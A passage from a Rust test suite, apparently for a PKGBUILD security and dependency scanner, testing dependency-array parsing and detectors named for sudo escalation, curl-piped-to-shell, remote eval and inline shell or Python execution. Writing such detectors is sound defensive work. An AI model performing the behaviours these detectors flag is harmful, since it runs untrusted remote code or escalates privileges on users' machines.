        assert!(sudo_escalation(clean).is_empty());
        assert!(curl_pipe_shell(clean).is_empty());
        assert!(eval_remote_exec(clean).is_empty());
        assert!(python_inline_exec(clean).is_empty());
        assert!(shell_c_exec(clean).is_empty());
    }

    #[test]
    fn unparseable_input_falls_back_to_none_not_panic() {
        assert!(curl_pipe_shell("{{{ not bash at all ]]]").is_empty());
    }

    #[test]
    fn pkgbuild_dependencies_resolves_versioned_and_quoted_entries() {
        let pkgbuild = r#"
pkgname=foo
depends=('glibc>=2.38' "openssl" 'zlib=1:1.3-1')
makedepends=(cmake ninja)
checkdepends=()
"#;
        let mut deps = pkgbuild_dependencies(pkgbuild, "x86_64").unwrap();
        deps.sort();
        assert_eq!(deps, vec!["cmake", "glibc", "ninja", "openssl", "zlib"]);
    }

    #[test]
    fn pkgbuild_dependencies_includes_current_arch_suffixed_array() {
        let pkgbuild = r#"
pkgname=foo
depends=('glibc')
depends_x86_64=('lib32-glibc')
depends_aarch64=('some-aarch64-only-lib')
"#;
        let mut deps = pkgbuild_dependencies(pkgbuild, "x86_64").unwrap();
        deps.sort();
        assert_eq!(deps, vec!["glibc", "lib32-glibc"]);
    }

    #[test]
    fn pkgbuild_dependencies_none_when_no_arrays_present_is_empty_not_none() {
        let pkgbuild = "pkgname=foo\npkgver=1.0\nbuild() { make }\n";
        assert_eq!(pkgbuild_dependencies(pkgbuild, "x86_64"), Some(Vec::new()));
    }

    #[test]
    fn pkgbuild_dependencies_bails_on_dynamic_element() {
        let pkgbuild = r#"
depends=('glibc' "$optional_dep")
"#;
        assert_eq!(pkgbuild_dependencies(pkgbuild, "x86_64"), None);
    }

    #[test]
    fn pkgbuild_dependencies_bails_on_non_array_assignment() {
        let pkgbuild = r#"
_deplist="glibc openssl"
depends=$_deplist
"#;
        assert_eq!(pkgbuild_dependencies(pkgbuild, "x86_64"), None);
    }
}
